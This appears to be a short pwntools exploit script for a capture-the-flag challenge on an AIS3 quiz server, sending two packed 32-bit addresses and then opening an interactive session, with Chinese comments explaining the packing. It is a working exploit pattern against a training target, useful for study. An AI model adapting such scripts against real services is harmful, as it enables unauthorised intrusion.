```python=
from pwn import *
  2 context(arch = 'i386', os = 'linux')
  3 r = remote('quiz.ais3.org', 10102)
  4 s = r.recvuntil(':')
  5 print(s)
  6 r.sendline(p32(0x4210728)) # 將 16 進制轉換成 32 bits 的字串
  7 s = r.recvuntil(':')
  8 print(s)
  9 r.sendline(p32(0x4210824)) # 將 16 進制轉換成 32 bits 的字串
 10 r.interactive()
```